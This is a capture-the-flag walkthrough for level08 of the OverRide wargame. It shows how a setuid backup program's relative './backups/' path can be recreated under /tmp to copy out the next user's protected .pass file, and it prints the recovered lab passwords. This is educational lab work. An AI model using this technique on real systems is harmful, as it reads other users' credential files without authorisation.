# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level08@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level08
password : 7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC

## Check the home directory and permissions
```bash
level08@OverRide:~$ ls -l
total 16
drwxrwx---+ 1 level09 users    60 Oct 19  2016 backups
-rwsr-s---+ 1 level09 users 12975 Oct 19  2016 level08
level08@OverRide:~$ ls -l backups/
total 0
level08@OverRide:~$ ls -la backups/
total 0
drwxrwx---+ 1 level09 users    60 Oct 19  2016 .
dr-xr-x---+ 1 level08 level08 100 Oct 19  2016 ..
-rwxrwx---+ 1 level09 users     0 Oct 19  2016 .log
level08@OverRide:~$
```
> We have an executable file level08 with the SUID bit set, owned by level09, and a backups directory owned by level09 with a .log file inside.

## Try to run the executable
```bash
level08@OverRide:~$ ./level08
Usage: ./level08 filename
ERROR: Failed to open (null) 					# it expects a filename as argument

level08@OverRide:~$ ./level08 backups/.log 		# Use the .log file in backups directory
ERROR: Failed to open ./backups/backups/.log 	# it trying to open a file in backups directory with the same name as the argument
level08@OverRide:~$ ./level08 .log
ERROR: Failed to open .log 						# we can't open the .log file in backups directory

level08@OverRide:~/backups$ echo "blabla" > test
bash: test: Permission denied 					# we can't write in backups directory
```

## Check the file type
```bash
level08@OverRide:~$ file level08
level08@OverRide:~$ file level08
level08: setuid setgid ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0xf8990336d0891364d2754de14a6cc793677b9122, not stripped
level08@OverRide:~$ file backups/.log
backups/.log: ASCII text
```
> It’s a 64-bit ELF executable, and the .log file is a text file.
It's not the same as previous levels we are dealing with a 64-bit binary.

## Decompile the executable with Ghidra software or online Decompiler Explorer (https://dogbolt.org)
- Open the executable in Ghidra, we need to import locally the executable.
```bash
❯ scp -P 42420 level08@127.0.0.1:level08 .
level08 100%   13KB 449.6KB/s   00:00
```
> Analyze the file in Ghidra (or review the provided source.c).
> Check the decompiled code (or provided source from angr on dogbolt.org).

## Code Analysis

The program takes a filename to backup into a .log file as argument.
It opens a ./backups/.log file to write, and update this from log_wrapper() function at the the start and the end of the backup process.
It opens the file in argument and create the path "./backups/" + filename, then writes the content of the original file to the backup file.

We can't create a file but the backups folder is level09 owned, like the .log file.
But we can read this file content only.
```bash
level08@OverRide:~$ cat backups/.log
LOG: Starting back up:
```

Or we can go in other directory with rights to write, like the /tmp and create the similar path to the backups directory.
We may execute the level08 binary with a path to a file in /tmp directory, and it will create a file in backups directory with the same name as the argument.

## Find the exploit
- Check the actual path
```bash
level08@OverRide:~/backups$ pwd
/home/users/level08/backups # it's like ~/backups
level08@OverRide:~/backups$ ls -la
-rwxrwx---+ 1 level09 users    33 Jun  1 16:57 .log
```

- Create the similar path to the backups directory in /tmp
```bash
level08@OverRide:/tmp$ mkdir backups
level08@OverRide:/tmp$ touch backups/.log
level08@OverRide:/tmp$ ls -lRa
drwxrwxr-x 2 level08 level08  60 Jun  1 17:09 backups

./backups:
-rw-rw-r-- 1 level08 level08  0 Jun  1 17:09 .log
```

- Run the level08 binary with from /tmp directory a let's get a try
```bash
level08@OverRide:/tmp$ echo "BlaBla" > test
level08@OverRide:/tmp$ ~/level08 test

level08@OverRide:/tmp$ ls -la backups/
-rw-rw-r-- 1 level08 level08 55 Jun  1 17:12 .log
-rw-rw---- 1 level09 users    7 Jun  1 17:12 test

level08@OverRide:/tmp$ cat backups/.log
LOG: Starting back up: test
LOG: Finished back up test

level08@OverRide:/tmp$ cat backups/test
BlaBla
```
> We can see that the program is creating a file in backups directory with the same name as the argument, and writing the content of the original file to the backup file.

# Exploit the level08 binary
We can try to read the .pass file of the next level09
```bash
level08@OverRide:/tmp$ ~/level08 ~/../level09/.pass
ERROR: Failed to open ./backups//home/users/level08/../level09/.pass
```

We have to create the same path as the .pass file in the backups directory of /tmp to avoid error
```bash
level08@OverRide:/tmp$ mkdir -p ./backups//home/users/level08/../level09/ # It will create the 2 levels folder in a home/users/ directory
level08@OverRide:/tmp/backups$ ls
home  test
level08@OverRide:/tmp/backups$ cd home/
level08@OverRide:/tmp/backups/home$ ls
users
level08@OverRide:/tmp/backups/home$ cd users/
level08@OverRide:/tmp/backups/home/users$ ls
level08  level09
level08@OverRide:/tmp/backups/home/users$ cd level09
level08@OverRide:/tmp/backups/home/users/level09$ ls
```

- Try again now with the created directories
```bash
level08@OverRide:/tmp$ ~/level08 ~/../level09/.pass
level08@OverRide:/tmp$ 					# No errors ! Great, let's check the backups directory
level08@OverRide:/tmp$ cat backups/.log
LOG: Starting back up: /home/users/level08/../level09/.pass
LOG: Finished back up /home/users/level08/../level09/.pass
level08@OverRide:/tmp$ ls backups/home/users/
level08  level09
level08@OverRide:/tmp$ cat backups/home/users/level09/.pass
fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
level08@OverRide:/tmp$
```

> We can see that the program is creating a file in backups directory with the same name as the argument, and writing the content of the original file to the backup file.

# Access level09
```bash
level08@OverRide:/tmp$ su level09
Password: fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   No canary found   NX enabled    PIE enabled     No RPATH   No RUNPATH   /home/users/level09/level09
level09@OverRide:~$
```
